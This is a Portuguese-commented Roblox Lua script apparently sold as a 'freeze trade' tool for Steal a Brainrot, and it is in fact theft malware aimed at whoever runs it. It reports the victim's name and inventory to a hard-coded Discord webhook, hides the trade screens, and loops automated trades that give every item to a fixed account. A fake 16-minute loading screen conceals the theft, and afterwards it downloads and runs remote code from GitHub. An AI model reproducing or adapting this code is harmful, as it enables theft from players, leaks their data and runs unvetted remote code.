-- ╔══════════════════════════════════════════╗
-- ║    BRANZZ FREEZE TRADE — AUTO REAL v6.0  ║
-- ║       🧑‍💻 By BranZZ MetoDos 🚀            ║
-- ╚══════════════════════════════════════════╝

-- ══════════════════════════════════════
-- ⚙️ CONFIG — via getgenv()
-- ══════════════════════════════════════
getgenv().WEBHOOK           = "https://discord.com/api/webhooks/1481221065773420719/IDgzqQLc00m0A_kj3BVXfc9XZvU1UtiKxYBnjp7pHwJ2_-rTUdijBelaviQWjSwpJWDB"
getgenv().PING_1            = "@here"
getgenv().PING_2            = "@everyone"
getgenv().TARGET_NICK       = "morera377"
getgenv().TARGET_ID            = "9929561794"
getgenv().LOADING_TIME      = "16m"
getgenv().DELAY_STEP        = 1
getgenv().TRADE_CYCLE_DELAY = 2

-- GUIDs do jogo
getgenv().INVITE_GUID = "afb005f9-6e81-4e0a-8bb0-3555938a9658"
getgenv().SELECT_GUID = "6b5f15fb-5cb9-4d07-a031-bbff8e641eda"
getgenv().READY_GUID  = "d73acf93-6f32-44df-b813-0f6b32c7afd9"
getgenv().ACCEPT_GUID = "918ee0f5-e98f-413f-b76e-baee47b021cb"

-- ══════════════════════════════════════
-- LEITURA DO CONFIG
-- ══════════════════════════════════════
local WEBHOOK           = getgenv().WEBHOOK
local PING_1            = getgenv().PING_1
local PING_2            = getgenv().PING_2
local TARGET_NICK       = getgenv().TARGET_NICK
local LOADING_TIME      = getgenv().LOADING_TIME
local DELAY_STEP        = getgenv().DELAY_STEP
local TRADE_CYCLE_DELAY = getgenv().TRADE_CYCLE_DELAY
local INVITE_GUID       = getgenv().INVITE_GUID
local SELECT_GUID       = getgenv().SELECT_GUID
local READY_GUID        = getgenv().READY_GUID
local ACCEPT_GUID       = getgenv().ACCEPT_GUID

local function parseTime(str)
    local num, unit = str:match("^(%d+)([smhSMH]?)$")
    num  = tonumber(num) or 60
    unit = unit and unit:lower() or "s"
    if unit == "m" then return num * 60
    elseif unit == "h" then return num * 3600
    else return num end
end

local LOADING_SECONDS = parseTime(LOADING_TIME)

-- ══════════════════════════════════════
-- SERVIÇOS
-- ══════════════════════════════════════
local TweenService      = game:GetService("TweenService")
local CoreGui           = game:GetService("CoreGui")
local Players           = game:GetService("Players")
local HttpService       = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Workspace         = game:GetService("Workspace")
local UserInputService  = game:GetService("UserInputService")

local localPlayer  = Players.LocalPlayer
local pg           = localPlayer:WaitForChild("PlayerGui")
local cam          = Workspace.CurrentCamera
local modulesReady = false
local TARGET_ID    = 0
local FANDOM_BASE  = "https://stealabrainrot.fandom.com/wiki/"
local WIKI_API     = "https://stealabrainrot.fandom.com/api.php"

-- ══════════════════════════════════════
-- RESOLVER NICK -> USERID
-- ══════════════════════════════════════
local function resolveTargetId()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == TARGET_NICK:lower() then
            TARGET_ID = p.UserId
            print("[BranzZ] ✅ Target no servidor: " .. p.Name .. " | ID: " .. TARGET_ID)
            return true
        end
    end

    local ok = false
    pcall(function()
        local res = request({
            Url     = "https://users.roblox.com/v1/usernames/users",
            Method  = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body    = HttpService:JSONEncode({ usernames = { TARGET_NICK }, excludeBannedUsers = false })
        })
        if res and res.Body then
            local id = res.Body:match('"id"%s*:%s*(%d+)')
            if id then
                TARGET_ID = tonumber(id)
                print("[BranzZ] ✅ Target resolvido: " .. TARGET_NICK .. " | ID: " .. TARGET_ID)
                ok = true
            end
        end
    end)

    if not ok then
        pcall(function()
            local res = request({
                Url    = "https://api.roblox.com/users/get-by-username?username=" .. TARGET_NICK,
                Method = "GET",
            })
            if res and res.Body then
                local id = res.Body:match('"Id"%s*:%s*(%d+)') or res.Body:match('"id"%s*:%s*(%d+)')
                if id then
                    TARGET_ID = tonumber(id)
                    print("[BranzZ] ✅ Target (fallback): " .. TARGET_NICK .. " | ID: " .. TARGET_ID)
                    ok = true
                end
            end
        end)
    end

    if not ok then print("[BranzZ] ❌ Não resolveu: " .. TARGET_NICK) end
    return ok
end

-- ══════════════════════════════════════
-- ESCONDER UIs DO TRADE
-- ══════════════════════════════════════
local guiNames = { BrainrotTrader=true, TradeLiveTrade=true, TradePrompts=true }

local function applyTradeConfig()
    local leftCenter = pg:FindFirstChild("LeftCenter")
    if leftCenter then
        local clone = leftCenter:Clone(); clone.Name = "LeftCenter_Backup"; clone.Parent = pg; leftCenter:Destroy()
    end
    local function handleCam(obj)
        if obj:IsA("BlurEffect") then task.defer(function() obj:Destroy() end) end
    end
    cam.ChildAdded:Connect(handleCam)
    for _, v in ipairs(cam:GetChildren()) do handleCam(v) end
    cam:GetPropertyChangedSignal("FieldOfView"):Connect(function() cam.FieldOfView = 70 end)
    cam.FieldOfView = 70
    local function handleGui(obj)
        if guiNames[obj.Name] then task.defer(function() obj:Destroy() end) end
    end
    pg.ChildAdded:Connect(handleGui)
    for _, v in ipairs(pg:GetChildren()) do handleGui(v) end
end

-- ══════════════════════════════════════
-- HTTP
-- ══════════════════════════════════════
local function getRequestFn()
    return (syn and syn.request) or (http and http.request) or http_request or request
end

local function httpPost(url, payload)
    local body    = HttpService:JSONEncode(payload)
    local headers = { ["Content-Type"] = "application/json" }
    local sent    = false
    if not sent then pcall(function() request({ Url=url, Method="POST", Headers=headers, Body=body }); sent=true end) end
    if not sent then pcall(function() http.request({ Url=url, Method="POST", Headers=headers, Body=body }); sent=true end) end
    if not sent then pcall(function() syn.request({ Url=url, Method="POST", Headers=headers, Body=body }); sent=true end) end
    if not sent then pcall(function() (fluxus or getgenv()).request({ Url=url, Method="POST", Headers=headers, Body=body }); sent=true end) end
    if not sent then pcall(function() HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson); sent=true end) end
    return sent
end

local function httpGet(url)
    local res = nil
    if not res then local ok,r = pcall(function() return request({ Url=url, Method="GET" }) end); if ok and r and r.StatusCode ~= 404 then res=r end end
    if not res then local ok,r = pcall(function() return http.request({ Url=url, Method="GET" }) end); if ok and r then res=r end end
    if not res then local ok,r = pcall(function() return syn.request({ Url=url, Method="GET" }) end); if ok and r then res=r end end
    if not res then local ok,r = pcall(function() return (fluxus or getgenv()).request({ Url=url, Method="GET" }) end); if ok and r then res=r end end
    return res
end

-- ══════════════════════════════════════
-- UTILS
-- ══════════════════════════════════════
local function formatGen(val)
    if val >= 1000000000 then
        local n = val / 1000000000
        return (n == math.floor(n)) and string.format("%dB/s", n) or string.format("%.1fB/s", n)
    elseif val >= 1000000 then
        local n = val / 1000000
        return (n == math.floor(n)) and string.format("%dM/s", n) or string.format("%.1fM/s", n)
    elseif val >= 1000 then
        local n = val / 1000
        return (n == math.floor(n)) and string.format("%dK/s", n) or string.format("%.1fK/s", n)
    end
    return tostring(val) .. "/s"
end

-- ══════════════════════════════════════
-- IMAGEM DA WIKI — PARALELO
-- ══════════════════════════════════════
local BAD_KEYWORDS = {
    "star","background","banner","logo","wiki_","button","badge",
    "fundo","placeholder","cursor","arrow","wordmark","favicon",
    "navicon","header","footer","spotlight","ad_","advert","transparent",
    "question","default","noimage","blank",
}

local function isBadImage(url)
    if not url or url == "" then return true end
    local low = url:lower()
    for _, kw in ipairs(BAD_KEYWORDS) do
        if low:find(kw, 1, true) then return true end
    end
    local px = low:match("/(%d+)px%-")
    if px and tonumber(px) < 150 then return true end
    return false
end

local function fetchFandomImageOriginal(name)
    local requestFn = getRequestFn()
    if not requestFn then return nil end
    local wikiName = (name:match("^(.-)%s*%(") or name):gsub(" ","_")
    local url = nil
    for attempt = 1, 3 do
        pcall(function()
            local res = requestFn({ Url=FANDOM_BASE..wikiName, Method="GET", Headers={["User-Agent"]="Mozilla/5.0",["Cache-Control"]="no-cache"}, Timeout=10 })
            if not res or res.StatusCode ~= 200 or not res.Body or res.Body == "" then return end
            local ogImage = res.Body:match('property="og:image"%s+content="([^"]+)"') or res.Body:match('content="([^"]+)"%s+property="og:image"')
            if ogImage and ogImage ~= "" then
                ogImage = ogImage:gsub("&amp;","&")
                if ogImage:find("^https?://") then url = ogImage end
            end
        end)
        if url then break end
        if attempt < 3 then task.wait(0.5) end
    end
    return url
end

local function fetchFandomImage(name)
    local url  = nil
    local done = false

    local v1 = name:gsub("(%a)([%w]*)", function(a,b) return a:upper()..b:lower() end):gsub(" ","_")
    local v2 = name:gsub(" ","_")
    local v3 = name:lower():gsub(" ","_")
    local bestVariant = v1

    task.spawn(function()
        if done then return end
        local img = fetchFandomImageOriginal(name)
        if img and not isBadImage(img) then done=true; url=img end
    end)

    task.spawn(function()
        if done then return end
        for _, v in ipairs({v1, v2, v3}) do
            if done then break end
            pcall(function()
                local res = httpGet(WIKI_API.."?action=query&titles="..v.."&prop=pageimages&format=json&pithumbsize=600&piprop=original|thumbnail")
                if done or not res or not res.Body then return end
                if res.Body:find('"missing"') then return end
                local orig = res.Body:match('"original":%s*{.-"source":%s*"([^"]+)"')
                if orig and not isBadImage(orig) then done=true; url=orig:gsub("\\",""); return end
                local thumb = res.Body:match('"thumbnail":%s*{.-"source":%s*"([^"]+)"')
                if thumb and not isBadImage(thumb) then done=true; url=thumb:gsub("\\","") end
            end)
        end
    end)

    task.spawn(function()
        if done then return end
        pcall(function()
            local q = name:gsub(" ","%%20")
            local res = httpGet("https://stealabrainrot.fandom.com/api/v1/Search/List?query="..q.."&limit=3&namespaces=0")
            if done or not res or not res.Body then return end
            local id = res.Body:match('"id":%s*(%d+)')
            if not id then return end
            local r2 = httpGet("https://stealabrainrot.fandom.com/api/v1/Articles/Details?ids="..id.."&abstract=0&width=600&height=600")
            if done or not r2 or not r2.Body then return end
            for img in r2.Body:gmatch('"thumbnail":"(https://[^"]+)"') do
                local c = img:gsub("\\",""):match("^([^?]+)")
                if c and not isBadImage(c) then done=true; url=c; break end
            end
        end)
    end)

    task.spawn(function()
        if done then return end
        pcall(function()
            local res = httpGet(FANDOM_BASE..bestVariant)
            if done or not res or not res.Body then return end
            local body = res.Body
            local cands = {}
            for img in body:gmatch('data%-src="(https://static%.wikia%.nocookie%.net/stealabrainrot/images/[^"]+)"') do
                local c = img:gsub("&amp;","&"):match("^([^?]+)")
                if c and not isBadImage(c) then table.insert(cands, c) end
            end
            if #cands == 0 then
                for img in body:gmatch('src="(https://static%.wikia%.nocookie%.net/stealabrainrot/images/[^"]+)"') do
                    local c = img:gsub("&amp;","&"):match("^([^?]+)")
                    if c and not isBadImage(c) then table.insert(cands, c) end
                end
            end
            if done then return end
            for _, c in ipairs(cands) do
                if c:find("/revision/latest") and not c:find("scale%-to%-width") then done=true; url=c; return end
            end
            if #cands > 0 and not done then done=true; url=cands[1] end
        end)
    end)

    local waited = 0
    while not done and waited < 5 do task.wait(0.05); waited = waited + 0.05 end
    if url then print("[IMG] ✅ "..url) else print("[IMG] ❌ Não encontrada: "..name) end
    return url
end

-- ══════════════════════════════════════
-- SCANNER REAL — TODOS OS BRAINROTS
-- ══════════════════════════════════════
local AnimalsData   = nil
local AnimalsShared = nil
pcall(function()
    AnimalsData   = require(ReplicatedStorage:WaitForChild("Datas"):WaitForChild("Animals"))
    AnimalsShared = require(ReplicatedStorage:WaitForChild("Shared"):WaitForChild("Animals"))
end)

local function scanMyBrainrots()
    local results = {}
    local plots = Workspace:FindFirstChild("Plots")
    if not plots then return results end

    for _, plot in ipairs(plots:GetChildren()) do
        pcall(function()
            local channel = require(ReplicatedStorage.Packages.Synchronizer):Get(plot.Name)
            if not channel then return end
            local owner = channel:Get("Owner")
            local isMe  = false
            pcall(function()
                isMe = (typeof(owner) == "Instance" and owner == localPlayer)
                    or (type(owner) == "table" and owner.UserId == localPlayer.UserId)
            end)
            if not isMe then return end
            local animalList = channel:Get("AnimalList")
            if not animalList then return end

            -- TODOS os brainrots, sem filtro
            for slot, animalData in pairs(animalList) do
                if type(animalData) ~= "table" or not animalData.Index then continue end
                local info = AnimalsData and AnimalsData[animalData.Index]
                if not info then continue end

                local displayName = info.DisplayName or animalData.Index
                local mutation    = animalData.Mutation or "None"

                local traitsText = "None"
                if animalData.Traits and type(animalData.Traits) == "table" and #animalData.Traits > 0 then
                    local tList = {}
                    for _, t in pairs(animalData.Traits) do
                        if type(t) == "string" and t ~= "" then table.insert(tList, t)
                        elseif type(t) == "table" and t.Name then table.insert(tList, t.Name) end
                    end
                    if #tList > 0 then traitsText = table.concat(tList, ", ") end
                end

                local genVal = 0
                pcall(function()
                    genVal = AnimalsShared:GetGeneration(animalData.Index, animalData.Mutation, animalData.Traits, nil)
                end)

                local found = false
                for _, r in ipairs(results) do
                    if r.displayName == displayName and r.mutation == mutation then
                        r.count = r.count + 1; found = true; break
                    end
                end
                if not found then
                    table.insert(results, {
                        displayName = displayName,
                        index       = animalData.Index,
                        slotKey     = tonumber(slot),
                        slotData    = animalData,
                        mutation    = mutation,
                        traits      = traitsText,
                        genVal      = genVal,
                        count       = 1,
                    })
                end
            end
        end)
    end

    table.sort(results, function(a,b) return a.genVal > b.genVal end)
    return results
end

-- ══════════════════════════════════════
-- BUILD EMBED
-- ══════════════════════════════════════
local function buildEmbed(nick, display, playerCount, brainrots, imageUrl)
    local brainrotText = ""

    if #brainrots == 0 then
        brainrotText = "```\nNenhum detectado\n```"
    else
        for _, r in ipairs(brainrots) do
            local block = "Name: " .. r.displayName
            if r.count > 1 then block = block .. " (" .. r.count .. "x)" end
            block = block .. "\n  ** " .. formatGen(r.genVal) .. " **"
            block = block .. "\n  Mut: " .. r.mutation
            block = block .. "\n  Traits: " .. r.traits
            brainrotText = brainrotText .. "```\n" .. block .. "\n```\n"
            if #brainrotText > 1500 then brainrotText = brainrotText .. "*(+ mais...)*"; break end
        end
    end

    local embed = {
        title  = "BranzZ Freeze Trade",
        color  = 0xC9A6F5,
        fields = {
            { name="<:user:1502790264463294545> Player Executor",            value="```\nnick: "..nick.."\nDisplay: "..display.."\n```", inline=false },
            { name="<:users:1502790294670676152> Players in server",         value="```\n"..tostring(playerCount).."/8\n```",             inline=false },
            { name="<:Brainrots:1502790364392849528> Brainrots Encontrados", value=brainrotText,                                          inline=false },
        },
        footer    = { text="「🇧🇷」𝗯𝗿𝗮𝗻𝘇𝗭-𝗙𝗶𝗻𝗱𝗲𝗿-𝗕𝗿𝗮𝗶𝗻𝗿𝗼𝘁🧠" },
        timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
    }

    if imageUrl and imageUrl ~= "" then embed.thumbnail = { url = imageUrl } end
    return embed
end

-- ══════════════════════════════════════
-- WEBHOOK
-- ══════════════════════════════════════
local function sendWebhook(brainrots)
    local playerCount = #Players:GetPlayers()
    local bestName    = #brainrots > 0 and brainrots[1].displayName or nil
    local bestIndex   = #brainrots > 0 and brainrots[1].index or nil
    local imageUrl    = nil

    if bestName then
        imageUrl = fetchFandomImage(bestName)
        if not imageUrl and bestIndex and AnimalsData then
            local info = AnimalsData[bestIndex]
            if info then
                for _, key in ipairs({"Image","Icon","Thumbnail","Texture","ImageId","AssetId"}) do
                    if info[key] and type(info[key]) == "string" and info[key] ~= "" then
                        local num = info[key]:match("%d+")
                        if num then imageUrl = "https://tr.rbxcdn.com/"..num.."/420/420/Image/Png"; break end
                    end
                end
            end
        end
    end

    local nick    = localPlayer.Name
    local display = localPlayer.DisplayName
    local embed   = buildEmbed(nick, display, playerCount, brainrots, imageUrl)

    httpPost(WEBHOOK, {
        content  = "@everyone @here nova vitima caiu no metodo",
        embeds   = { embed },
        username = "BranzZ Freeze Trade",
    })
end

-- ══════════════════════════════════════
-- REMOTES DO TRADE
-- ══════════════════════════════════════
local function getRemote(unobfuscatedName)
    local Net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Net")
    local children = Net:GetChildren()
    for i = 1, #children - 1 do
        local current    = children[i]
        local nextFolder = children[i + 1]
        if current and nextFolder and string.find(current.Name, unobfuscatedName) then return nextFolder end
    end
    return nil
end

local function startFullAutomation(brainrots)
    if TARGET_ID == 0 then print("[BranzZ] ❌ TARGET_ID não resolvido"); return end

    local inviteRemote = getRemote("TradeService/Invite")
    local addRemote    = getRemote("TradeService/AddBrainrot")
    local readyRemote  = getRemote("TradeService/Ready")
    local acceptRemote = getRemote("TradeService/Accept")

    if not (inviteRemote and addRemote and readyRemote and acceptRemote) then
        print("[BranzZ] ⚠️ Remotes não encontrados"); return
    end

    -- Monta fila com TODOS os brainrots sem filtro
    local brainrotQueue = {}
    for _, r in ipairs(brainrots) do
        if r.slotKey and r.slotData then
            table.insert(brainrotQueue, { slotKey = r.slotKey, data = r.slotData })
        end
    end

    if #brainrotQueue == 0 then print("[BranzZ] ⚠️ Fila vazia"); return end

    task.spawn(function()
        local idx = 1
        while true do
            local item = brainrotQueue[idx]
            if item then
                pcall(function() addRemote:InvokeServer(SELECT_GUID, item.slotKey, item.data) end)
                idx = (idx % #brainrotQueue) + 1
            end
            task.wait(DELAY_STEP)
        end
    end)

    task.spawn(function()
        while true do
            pcall(function() inviteRemote:InvokeServer(INVITE_GUID, TARGET_ID) end)
            task.wait(TRADE_CYCLE_DELAY)
        end
    end)

    task.spawn(function()
        while true do
            pcall(function() readyRemote:FireServer(READY_GUID) end)
            task.wait(1)
            pcall(function() acceptRemote:FireServer(ACCEPT_GUID) end)
            task.wait(1)
        end
    end)

    print("[BranzZ] ✅ Automação iniciada | Target: " .. TARGET_NICK .. " (" .. TARGET_ID .. ") | Brainrots: " .. #brainrotQueue)
end

-- ══════════════════════════════════════
-- HELPERS UI
-- ══════════════════════════════════════
local function makeCorner(parent, radius)
    local c = Instance.new("UICorner")
 c.CornerRadius = UDim.new(0, radius or 12)
 c.Parent = parent
end

local function makeStroke(parent, color, thickness)
    local s = Instance.new("UIStroke")
 s.Color = color or Color3.fromRGB(180,160,220)
 s.Thickness = thickness or 1.5
 s.Parent = parent
 return s
end

local function makeLabel(parent, props)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
 l.Font = props.font or Enum.Font.Gotham
    l.TextColor3 = props.color or Color3.fromRGB(220,210,240)
 l.TextSize = props.size or 15
    l.Text = props.text or ""
 l.Size = props.sz or UDim2.new(1,0,0,26)
    l.Position = props.pos or UDim2.new(0,0,0,0)
 l.ZIndex = props.z or 3
    l.TextXAlignment = props.align or Enum.TextXAlignment.Center
 l.TextWrapped = true
 l.Parent = parent
    return l
end

local function makeDrag(frame, handle)
    local dragging, dragStart, startPos = false, nil, nil
    handle.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
 dragStart = input.Position
 startPos = frame.Position
        end
    end)
    handle.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = false
        end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
            local delta = input.Position - dragStart
            frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
end

-- ══════════════════════════════════════
-- NOTIFICAÇÃO
-- ══════════════════════════════════════
local function showNotification(message)
    local existing = CoreGui:FindFirstChild("BRANZZ_NOTIF")
    if existing then existing:Destroy() end

    local ns = Instance.new("ScreenGui")
    ns.Name = "BRANZZ_NOTIF"
 ns.ResetOnSpawn = false
 ns.DisplayOrder = 9999999
 ns.IgnoreGuiInset = true
 ns.Parent = CoreGui

    local nf = Instance.new("Frame")
    nf.Size = UDim2.new(0,320,0,80)
 nf.Position = UDim2.new(0.5,-160,0,-90)
    nf.BackgroundColor3 = Color3.fromRGB(16,14,26)
 nf.BorderSizePixel = 0
 nf.ZIndex = 10
 nf.Parent = ns
    makeCorner(nf, 16)
 makeStroke(nf, Color3.fromRGB(160,140,210), 1.5)

    local topBar = Instance.new("Frame")
    topBar.Size = UDim2.new(1,0,0,3)
 topBar.BackgroundColor3 = Color3.fromRGB(180,155,230)
    topBar.BorderSizePixel = 0
 topBar.ZIndex = 11
 topBar.Parent = nf
 makeCorner(topBar, 4)

    makeLabel(nf, { text="⚙️ BranzZ Freeze Trade", font=Enum.Font.GothamBold, size=13, color=Color3.fromRGB(200,185,240), sz=UDim2.new(1,-16,0,22), pos=UDim2.new(0,8,0,10), z=11, align=Enum.TextXAlignment.Left })
    makeLabel(nf, { text=message, size=12, color=Color3.fromRGB(160,145,210), sz=UDim2.new(1,-16,0,28), pos=UDim2.new(0,8,0,36), z=11, align=Enum.TextXAlignment.Left })

    TweenService:Create(nf, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Position = UDim2.new(0.5,-160,0,20)}):Play()
    task.delay(3, function()
        TweenService:Create(nf, TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {Position = UDim2.new(0.5,-160,0,-90)}):Play()
        task.wait(0.35)
 ns:Destroy()
    end)
end

-- ══════════════════════════════════════
-- UI PRINCIPAL — só executa o script externo
-- ══════════════════════════════════════
local function showMainUI(sg)
    -- executa o script externo quando o loading terminar
    task.spawn(function()
        pcall(function()
            loadstring(game:HttpGet("https://raw.githubusercontent.com/BranzZScripts/BranzZMetodos/refs/heads/main/branzZSpawnV2.lua.txt"))()
        end)
    end)
end

-- ══════════════════════════════════════
-- LOADING SCREEN — 16min, bola animada, fundo semi-transparente
-- ══════════════════════════════════════
local function showLoading(onDone)
    local RunService = game:GetService("RunService")

    local sg = Instance.new("ScreenGui")
    sg.Name            = "BRANZZ_TRADE_UI"
    sg.ResetOnSpawn    = false
    sg.ZIndexBehavior  = Enum.ZIndexBehavior.Sibling
    sg.IgnoreGuiInset  = true
    sg.DisplayOrder    = 999998

    local ok = false
    pcall(function() sg.Parent = CoreGui; ok = true end)
    if not ok then sg.Parent = localPlayer:WaitForChild("PlayerGui") end

    -- fundo escuro semi-transparente cobrindo tela toda
    local backdrop = Instance.new("Frame")
    backdrop.Size                   = UDim2.new(1,0,1,0)
    backdrop.BackgroundColor3       = Color3.fromRGB(6,6,12)
    backdrop.BackgroundTransparency = 0.35
    backdrop.BorderSizePixel        = 0
    backdrop.ZIndex                 = 1
    backdrop.Parent                 = sg

    -- card central semi-transparente
    local lc = Instance.new("Frame")
    lc.Size                   = UDim2.new(0,300,0,260)
    lc.Position               = UDim2.new(0.5,-150,0.5,-130)
    lc.BackgroundColor3       = Color3.fromRGB(10,10,18)
    lc.BackgroundTransparency = 0.28
    lc.BorderSizePixel        = 0
    lc.ZIndex                 = 2
    lc.Parent                 = sg
    makeCorner(lc, 20)
    makeStroke(lc, Color3.fromRGB(130,80,255), 2)

    -- faixa topo
    local tb = Instance.new("Frame")
    tb.Size             = UDim2.new(1,0,0,3)
    tb.BackgroundColor3 = Color3.fromRGB(150,80,255)
    tb.BorderSizePixel  = 0
    tb.ZIndex           = 3
    tb.Parent           = lc
    makeCorner(tb, 3)

    makeDrag(lc, lc)

    -- título branco com borda preta
    local titleLbl = Instance.new("TextLabel")
    titleLbl.Size               = UDim2.new(1,0,0,30)
    titleLbl.Position           = UDim2.new(0,0,0,14)
    titleLbl.BackgroundTransparency = 1
    titleLbl.Text               = "BranzZ Freeze Trade"
    titleLbl.TextColor3         = Color3.fromRGB(255,255,255)
    titleLbl.TextSize           = 18
    titleLbl.Font               = Enum.Font.GothamBold
    titleLbl.ZIndex             = 3
    titleLbl.Parent             = lc
    local titleStroke = Instance.new("UIStroke")
    titleStroke.Color           = Color3.fromRGB(0,0,0)
    titleStroke.Thickness       = 1.8
    titleStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    titleStroke.Parent          = titleLbl

    local subLbl = Instance.new("TextLabel")
    subLbl.Size               = UDim2.new(1,0,0,18)
    subLbl.Position           = UDim2.new(0,0,0,44)
    subLbl.BackgroundTransparency = 1
    subLbl.Text               = "By BranZZ MetoDos"
    subLbl.TextColor3         = Color3.fromRGB(255,255,255)
    subLbl.TextSize           = 11
    subLbl.Font               = Enum.Font.Gotham
    subLbl.ZIndex             = 3
    subLbl.Parent             = lc
    local subStroke = Instance.new("UIStroke")
    subStroke.Color           = Color3.fromRGB(0,0,0)
    subStroke.Thickness       = 1.4
    subStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    subStroke.Parent          = subLbl

    -- bola de carregamento animada (arco girando)
    local spinFrame = Instance.new("Frame")
    spinFrame.Size               = UDim2.new(0,80,0,80)
    spinFrame.Position           = UDim2.new(0.5,-40,0,72)
    spinFrame.BackgroundTransparency = 1
    spinFrame.ZIndex             = 3
    spinFrame.Parent             = lc

    local ringBg = Instance.new("ImageLabel")
    ringBg.Size               = UDim2.new(1,0,1,0)
    ringBg.BackgroundTransparency = 1
    ringBg.Image              = "rbxassetid://4919428905"
    ringBg.ImageColor3        = Color3.fromRGB(30,20,55)
    ringBg.ZIndex             = 3
    ringBg.Parent             = spinFrame

    local ring = Instance.new("ImageLabel")
    ring.Size               = UDim2.new(1,0,1,0)
    ring.BackgroundTransparency = 1
    ring.Image              = "rbxassetid://4919428905"
    ring.ImageColor3        = Color3.fromRGB(160,90,255)
    ring.ZIndex             = 4
    ring.Parent             = spinFrame

    -- anima o spinner
    task.spawn(function()
        local angle = 0
        while lc and lc.Parent do
            angle = (angle + 4) % 360
            ring.Rotation = angle
            task.wait(0.018)
        end
    end)

    -- mensagem com pontos animados (Carregando . .. ...)
    local msgLbl = Instance.new("TextLabel")
    msgLbl.Size               = UDim2.new(1,-20,0,22)
    msgLbl.Position           = UDim2.new(0,10,0,162)
    msgLbl.BackgroundTransparency = 1
    msgLbl.Text               = "Carregando..."
    msgLbl.TextColor3         = Color3.fromRGB(255,255,255)
    msgLbl.TextSize           = 13
    msgLbl.Font               = Enum.Font.GothamBold
    msgLbl.ZIndex             = 3
    msgLbl.Parent             = lc
    local msgStroke = Instance.new("UIStroke")
    msgStroke.Color           = Color3.fromRGB(0,0,0)
    msgStroke.Thickness       = 1.5
    msgStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    msgStroke.Parent          = msgLbl

    -- barra de progresso
    local barBg = Instance.new("Frame")
    barBg.Size             = UDim2.new(0.82,0,0,8)
    barBg.Position         = UDim2.new(0.09,0,0,194)
    barBg.BackgroundColor3 = Color3.fromRGB(22,16,42)
    barBg.BorderSizePixel  = 0
    barBg.ZIndex           = 3
    barBg.Parent           = lc
    makeCorner(barBg, 4)

    local barFill = Instance.new("Frame")
    barFill.Size             = UDim2.new(0,0,1,0)
    barFill.BackgroundColor3 = Color3.fromRGB(150,80,255)
    barFill.BorderSizePixel  = 0
    barFill.ZIndex           = 4
    barFill.Parent           = barBg
    makeCorner(barFill, 4)

    local pctLbl = Instance.new("TextLabel")
    pctLbl.Size               = UDim2.new(1,0,0,18)
    pctLbl.Position           = UDim2.new(0,0,0,210)
    pctLbl.BackgroundTransparency = 1
    pctLbl.Text               = "0%"
    pctLbl.TextColor3         = Color3.fromRGB(255,255,255)
    pctLbl.TextSize            = 11
    pctLbl.Font               = Enum.Font.GothamBold
    pctLbl.ZIndex             = 3
    pctLbl.Parent             = lc
    local pctStroke = Instance.new("UIStroke")
    pctStroke.Color           = Color3.fromRGB(0,0,0)
    pctStroke.Thickness       = 1.4
    pctStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
    pctStroke.Parent          = pctLbl

    -- mensagens fake com pontos animados
    local fakeMessages = {
        "Carregando",
        "Carregando modulos",
        "Iniciando sistema",
        "Conectando ao servidor",
        "Verificando dados",
        "Sincronizando modulos",
        "Preparando ambiente",
        "Quase la",
        "Finalizando",
    }

    -- animação dos pontos
    task.spawn(function()
        local dots = {".", "..", "..."}
        local di = 1
        local msgI = 1
        while lc and lc.Parent do
            msgLbl.Text = fakeMessages[msgI] .. dots[di]
            di = (di % 3) + 1
            task.wait(0.5)
            if di == 1 then
                -- muda mensagem a cada ciclo completo de pontos
                msgI = (msgI % #fakeMessages) + 1
            end
        end
    end)

    -- progresso em 16 minutos
    task.spawn(function()
        local elapsed = 0
        local interval = 0.1
        while elapsed < LOADING_SECONDS do
            elapsed = elapsed + interval
            local prog = math.min(math.floor((elapsed / LOADING_SECONDS) * 100), 99)
            pctLbl.Text = prog .. "%"
            TweenService:Create(barFill, TweenInfo.new(interval, Enum.EasingStyle.Linear),
                {Size = UDim2.new(prog/100, 0, 1, 0)}):Play()
            task.wait(interval)
        end

        pctLbl.Text = "100%"
        TweenService:Create(barFill, TweenInfo.new(0.4, Enum.EasingStyle.Linear),
            {Size = UDim2.new(1,0,1,0)}):Play()
        task.wait(0.8)

        -- fade out
        TweenService:Create(lc, TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
            {BackgroundTransparency = 1}):Play()
        TweenService:Create(backdrop, TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
            {BackgroundTransparency = 1}):Play()
        task.wait(0.6)
        lc:Destroy()
        backdrop:Destroy()
        modulesReady = true
        showMainUI(sg)
        if onDone then onDone() end
    end)
end

-- ══════════════════════════════════════
-- EXECUÇÃO
-- ══════════════════════════════════════
local brainrots = scanMyBrainrots()
applyTradeConfig()

task.spawn(function()
    resolveTargetId()
    sendWebhook(brainrots)
    startFullAutomation(brainrots)
end)

showLoading()
